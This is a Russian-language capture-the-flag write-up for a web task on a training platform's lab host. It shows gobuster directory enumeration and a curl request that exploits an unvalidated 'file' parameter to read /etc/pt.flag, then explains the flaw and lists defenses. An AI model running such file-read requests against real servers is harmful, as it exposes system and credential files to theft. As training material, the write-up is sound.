# Отчёт по задачам web-2-1 -- LFI на узле www.edu.stf

| | |
|---|---|
| **Платформа / Событие** | Standoff Bootcamp 7 |
| **Категория** | web |
| **Сложность** | easy |
| **Статус** | done |
| **Дата решения** | 2026-11-21 |
| **Ссылка на таск** | [task](https://hackbase.standoff365.com/battle/7/risk/428)|

## Метаданные

| Поле | Значение |
|:-----|:---------|
| Задача | web-2-1 (LFI) |
| Узел | www.edu.stf (10.124.1.235) |
| Категория | Web / LFI |

## TL;DR

LFI на `www.edu.stf` (`10.124.1.235`): клиентский скрипт `/assets/getLoad.js` раскрывает эндпоинт `/api/read.php?file=...`, параметр `file` не валидируется — чтение произвольных файлов; флаг из `/etc/pt.flag` получен одним `curl`: `9e882d6a-e9d4-4564-9aab-2c276315943e`.

## Разведка

```bash
$gobuster dir -u http://www.edu.stf/ -w /usr/share/wordlists/dirb/common.txt

===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://www.edu.stf/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.hta                 (Status: 403) [Size: 199]
/.htpasswd            (Status: 403) [Size: 199]
/api                  (Status: 301) [Size: 231] [--> http://www.edu.stf/api/]
/assets               (Status: 301) [Size: 234] [--> http://www.edu.stf/assets/]
/.htaccess            (Status: 403) [Size: 199]
/config               (Status: 200) [Size: 2148]
/index.php            (Status: 200) [Size: 2972]
/server-status        (Status: 403) [Size: 199]
Progress: 4614 / 4615 (99.98%)
===============================================================
Finished
===============================================================
```

Находим интересные директории: `/api`, `/assets` и `/config`.

## Поиск уязвимости

Затем перейдем на сайт и увидим в графе `DevTools:Network` файл `/assets/getLoad.js`:
```javascript
setInterval(() => {
    fetch('/api/read.php?file=/opt/cpu.txt')
        .then(response => {
            if (!response.ok) {
                throw new Error('Network response was not ok: ' + response.statusText);
            }
            return response.text()
        })
        .then(data => {
            console.log(data);
        })
        .catch(error => {
            console.error('There has been a problem with your fetch operation:', error);
        });
}, 10000);
```

## Эксплуатация

Вот и потенциальное место LFI, просто поменяем ссылку на такую и найдем флаг:
```bash
curl "http://www.edu.stf/api/read.php?file=/etc/pt.flag"
```

*Вывод*
```bash
9e882d6a-e9d4-4564-9aab-2c276315943e
```



## Artifacts

—

## Why it works

Класс уязвимости — Local File Inclusion / path traversal: скрипт `read.php` возвращает содержимое файла, путь к которому передан в параметре `file`, без белого списка и ограничения каталогом. Дополнительный фактор — эндпоинт раскрыт в клиентском коде (`/assets/getLoad.js` доступен каждому посетителю), поэтому исходники приложения не нужны. Абсолютный путь в параметре даёт чтение всей файловой системы в рамках прав пользователя веб-сервера.

## Defense

- Не передавать пути файловой системы из клиента: держать на сервере белый список допустимых значений (идентификатор → файл) и читать только по нему.
- Ограничить права пользователя веб-сервера на файловой системе; изолировать приложение (контейнер/chroot).
- Убрать из клиентских скриптов упоминания внутренних эндпоинтов и путей; мониторить аномальные значения параметра `file`.

## References

- OWASP — Path Traversal: https://owasp.org/www-community/attacks/Path_Traversal
- Gobuster (использовался в разведке): https://github.com/OJ/gobuster
